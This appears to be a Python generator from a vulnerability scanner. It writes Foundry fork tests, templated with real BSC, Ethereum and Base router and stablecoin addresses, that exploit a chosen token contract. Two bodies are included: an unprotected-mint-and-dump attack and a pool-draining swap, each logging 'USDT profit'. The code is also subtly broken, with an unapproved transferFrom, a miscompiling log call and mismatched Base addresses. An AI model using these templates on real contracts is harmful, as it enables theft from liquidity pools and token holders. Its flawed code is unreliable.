"""Economic simulation generator.

Creates Foundry fork-test `.t.sol` files that simulate exploitation
of detected vulnerabilities on a forked chain.
"""

import os

FOUNDRY_TEST_TEMPLATE = '''// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "forge-std/console.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IUniswapV2Router {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint amountIn,
        uint amountOutMin,
        address[] calldata path,
        address to,
        uint deadline
    ) external;
    function getAmountsOut(uint amountIn, address[] calldata path) external view returns (uint[] memory);
    function getPair(address, address) external view returns (address);
}

/// @notice Exploit simulation for __TARGET_NAME__ (__TARGET_ADDR__)
/// @dev forge test --match-contract ExploitSim --fork-url $RPC_URL -vvv
contract ExploitSim is Test {
    address constant TARGET = __TARGET_ADDR__;
    address constant ROUTER = __ROUTER__;
    address constant USDT = __USDT__;

    IERC20 targetToken = IERC20(TARGET);
    IUniswapV2Router router = IUniswapV2Router(ROUTER);

    address attacker = address(0xDEAD);
    address pair;

    function setUp() public {
        vm.createSelectFork(vm.rpcUrl("bsc"));

        pair = router.getPair(USDT, TARGET);
        vm.label(pair, "Pair");

        vm.deal(attacker, 1000 ether);
    }

    function testExploit() public {
        vm.startPrank(attacker);

        uint256 usdtBefore = IERC20(USDT).balanceOf(attacker);
        uint256 targetBefore = targetToken.balanceOf(attacker);

        __EXPLOIT_BODY__

        uint256 usdtAfter = IERC20(USDT).balanceOf(attacker);
        uint256 profit = usdtAfter > usdtBefore ? usdtAfter - usdtBefore : 0;

        console.log("USDT profit:", profit);
        console.log("Exploit:", profit > 0 ? "SUCCESS" : "FAILED");

        vm.stopPrank();
    }
}
'''

SYNC_EXPLOIT_BODY = '''uint256 flashLoanAmount = 100_000 * 1e18;
        uint256 pairBalance = IERC20(USDT).balanceOf(pair);
        emit log_named_uint("Pair USDT balance", pairBalance);

        if (pairBalance >= flashLoanAmount) {
            IERC20(USDT).transferFrom(pair, address(this), flashLoanAmount);

            address[] memory path = new address[](2);
            path[0] = USDT;
            path[1] = TARGET;
            IERC20(USDT).approve(ROUTER, flashLoanAmount);
            router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                flashLoanAmount, 0, path, attacker, block.timestamp
            );

            uint256 targetBalance = targetToken.balanceOf(attacker);
            emit log_named_uint("Target tokens from swap", targetBalance);

            address[] memory sellPath = new address[](2);
            sellPath[0] = TARGET;
            sellPath[1] = USDT;
            targetToken.approve(ROUTER, targetBalance);
            router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                targetBalance, 0, sellPath, attacker, block.timestamp
            );

            IERC20(USDT).transfer(pair, flashLoanAmount);
        }'''

MINT_EXPLOIT_BODY = '''// Unprotected mint: the attacker mints unlimited tokens
        targetToken.approve(ROUTER, type(uint256).max);
        uint256 mintAmount = 1_000_000_000 * 1e18;
        // If mint() is public:
        (bool ok,) = TARGET.call(abi.encodeWithSignature("mint(address,uint256)", attacker, mintAmount));
        emit log("mint() called, success:", ok);

        uint256 targetBalance = targetToken.balanceOf(attacker);
        emit log_named_uint("Minted balance", targetBalance);

        if (targetBalance > 0 && pair != address(0)) {
            address[] memory sellPath = new address[](2);
            sellPath[0] = TARGET;
            sellPath[1] = USDT;
            targetToken.approve(ROUTER, targetBalance);
            router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                targetBalance, 0, sellPath, attacker, block.timestamp
            );
        }'''


CHAIN_ADDRS = {
    "bsc": {
        "router": "0x10ED43C718714eb63d5aA57B78B54704E256024E",
        "weth": "0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c",
        "usdt": "0x55d398326f99059fF775485246999027B3197955",
    },
    "ethereum": {
        "router": "0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D",
        "weth": "0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2",
        "usdt": "0xdAC17F958D2ee523a2206206994597C13D831ec7",
    },
    "base": {
        "router": "0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D",
        "weth": "0x4200000000000000000000000000000000000006",
        "usdt": "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913",
    },
}


def generate_foundry_test(addr, chain, exploit_type, output_dir="simulations"):
    """Generate a Foundry fork test that simulates the exploit on a forked chain."""
    os.makedirs(output_dir, exist_ok=True)

    chain_addrs = CHAIN_ADDRS.get(chain, CHAIN_ADDRS["bsc"])

    if "sync" in exploit_type.lower():
        exploit_body = SYNC_EXPLOIT_BODY
    elif "mint" in exploit_type.lower():
        exploit_body = MINT_EXPLOIT_BODY
    else:
        exploit_body = SYNC_EXPLOIT_BODY

    test_code = (
        FOUNDRY_TEST_TEMPLATE
        .replace("__TARGET_ADDR__", f"address({addr})")
        .replace("__TARGET_NAME__", f"target_{addr[:8]}")
        .replace("__ROUTER__", f"address({chain_addrs['router']})")
        .replace("__USDT__", f"address({chain_addrs['usdt']})")
        .replace("__WETH__", f"address({chain_addrs['weth']})")
        .replace("__EXPLOIT_BODY__", exploit_body)
    )

    out_path = os.path.join(output_dir, f"ExploitSim_{addr[:8]}.t.sol")
    with open(out_path, "w", encoding="utf-8") as f:
        f.write(test_code)

    return out_path
